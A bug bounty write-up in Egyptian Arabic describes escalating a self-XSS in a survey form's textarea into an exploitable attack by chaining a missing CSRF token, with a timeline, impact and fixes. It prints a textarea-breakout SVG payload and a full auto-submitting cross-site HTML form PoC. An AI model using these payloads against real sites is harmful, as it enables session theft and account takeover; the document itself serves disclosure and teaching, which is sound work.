# من self-XSS لثغرة مقبولة: إزاي CSRF ناقص قلب التقرير

| | |
|---|---|
| النوع | Reflected XSS (self-XSS اتقلب بـ CSRF) |
| البرنامج | برنامج VDP على HackerOne، الاسم مش منشور |
| التقرير | #2913523 |
| الخطورة | 4.7 — Medium |
| الحالة | Triaged |

## الملخص

فورم فيدباك كان بيرجع قيمة المستخدم زي ما هي جوه `<textarea>` في الـ HTML، من غير encoding. لو وقفت عند كده، دي self-XSS: المستخدم بيكتب الـ payload بإيده. أول رد من الـ triage كان بالظبط كده، وطلب دليل إن الـ payload ممكن يوصل من غير ما الضحية يكتبه.

الـ endpoint نفسه مكانش فيه CSRF token. يعني أي صفحة على الإنترنت تقدر تعمل POST وتحط الـ payload مكان الضحية. ده اللي خلى التقرير يتقبل.

## البيئة

- صفحة فيدباك (survey) على subdomain تابع للتارجت.
- الإرسال POST من نوع `multipart/form-data`، وفيه مجموعة حقول `sg_*`: session id، survey id، page id.
- حقول الأسئلة اسمها بالشكل `sgE-<survey>-<page>-<question>`، والقيمة اللي بتبعتها بترجع تاني جوه HTML الرد.

> اسم الهوست والمسار والقيم الحساسة مستبدلة هنا. أسماء الحقول وشكل الريكوست زي ما هما.

## الخطوة 1: كسر الـ textarea

حقل واحد من حقول الأسئلة، `sgE-<survey>-1-15`، بيترندر جوه `<textarea>` من غير HTML encoding. قفل التاج وتركيب handler على SVG كان كفاية:

```
XSSS</textarea> <sVg/onload=alert(1337)>
```

خطوات التنفيذ:

1. افتح صفحة الفيدباك.
2. حط الـ payload في الحقل.
3. اعترض الـ POST في Burp Suite وابعته لـ Repeater.
4. اعمل forward، وبعدين اعرض الـ response في البراوزر.
5. الـ alert اشتغل.

الانعكاس مش محتاج تسجيل دخول، وبيحصل في body الرد نفسه، مش في redirect ولا fragment.

## الخطوة 2: أول رد — "دي self-XSS"

الـ triage رد إن الثغرة self-XSS، مش قابلة للاستغلال مباشرة، وإنها زي ما تطلب من المستخدم يلزق JavaScript في الـ console. وطلب بشكل صريح: proof-of-concept شغال من غير ما الضحية يدخل الـ payload بنفسه.

الطلب ده كان واضح: الـ sink موجود، فاضل التوصيلة.

## الخطوة 3: الـ endpoint مكانش فيه CSRF token

الـ POST مكانش شايل أي anti-CSRF token، والـ session id كان ماشي جوه الـ body (`sg_sessionid`)، ومفيش حاجة بتربط الريكوست بـ origin موثوق. يعني أي موقع يقدر يعمل الريكوست.

يعني الـ payload مش لازم يجي من الضحية. بيجي من صفحة المهاجم، والرد بيتنفذ في origin التارجت.

```html
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>CSRF POST Request</title>
</head>
<body>
    <form id="csrfForm" action="https://target.com/<survey-endpoint>" method="POST" enctype="multipart/form-data">
        <input type="hidden" name="sg_navchoice" value="">
        <input type="hidden" name="sg_currentpageid" value="1">
        <input type="hidden" name="sg_surveyident" value="<survey-id>">
        <input type="hidden" name="sg_sessionid" value="<session-id>">
        <input type="hidden" name="sg_high_contrast" value="false">
        <input type="hidden" name="sg_cint_panelist" value="">
        <input type="hidden" name="sg_interactionlevel" value="0">
        <input type="hidden" name="sg_interactionlevel_sig" value="origin-0">
        <input type="hidden" name="sgE-<survey>-1-8" value="xss">
        <input type="hidden" name="sgE-<survey>-1-9" value="xss">
        <input type="hidden" name="sgE-<survey>-1-15" value="xss</textarea><svg/onload=prompt(1337)>">
        <input type="hidden" name="sgE-<survey>-1-13" value="xss">
        <input type="hidden" name="sGizmoSubmitButton" value="Submit">
    </form>
    <script>
        document.getElementById("csrfForm").submit();
    </script>
</body>
</html>
```

تحفظ الملف بامتداد `.html` وتفتحه، والبراوزر بيبعت الـ POST cross-site لوحده. الرد بيترندر في origin التارجت والسكريبت بيشتغل هناك. زيارة صفحة واحدة هي كل التفاعل.

## النتيجة

- 24 ديسمبر 2024: التقرير اتبعت.
- 26 ديسمبر 2024: الـ triage رد بـ self-XSS وطلب دليل إضافي.
- 13 يناير 2025: اتبعت سلسلة الـ CSRF مع ملف HTML للـ PoC.
- 15 يناير 2025: اتأكد، الخطورة 4.7 Medium، وراح لمراجعة البرنامج.
- 7 فبراير 2025: Triaged.

## الأثر

تنفيذ JavaScript في origin التارجت بيفتح:

- سرقة الـ session والكوكيز، ومنها account takeover.
- تنفيذ أفعال باسم الضحية.
- تحويل المستخدم لموقع تحت سيطرة المهاجم.
- التحكم في محتوى الفيدباك نفسه.

## السبب الجذري والإصلاح

السبب: input المستخدم بيوصل HTML من غير encoding، والريكوست اللي شايله مفيهوش CSRF protection. أي واحدة لوحدها بتقلل الضرر، والاتنين مع بعض بيخلوا الـ sink متاح من أي مكان على الإنترنت.

الإصلاح، بالترتيب:

1. HTML encoding لكل output: `<`, `>`, `"`, `'`, `&`.
2. CSRF token والتحقق من `Origin`/`Referer` على الريكوستات اللي بتغيّر state، ومتحطش الـ session id في hidden field.
3. CSP تمنع inline script وevent handlers.
4. متثقش في أي حقل `sg_*` العميل يقدر يحطه.

## الدروس

- "self-XSS" بتوصف طريقة التوصيل، مش الـ sink. اسأل: أقدر أوصل الـ payload؟ لو الريكوست مفيهوش CSRF protection، الإجابة غالباً أيوه.
- CSRF token ناقص بيرفع كل انعكاس على الـ endpoint من "محتاج تعاون الضحية" لـ "محتاج زيارة واحدة".
- ملاحظات الـ triage هي spec. لما المحلل يقولك بالظبط إيه الدليل اللي محتاجه، اعمله بدل ما تجادل.
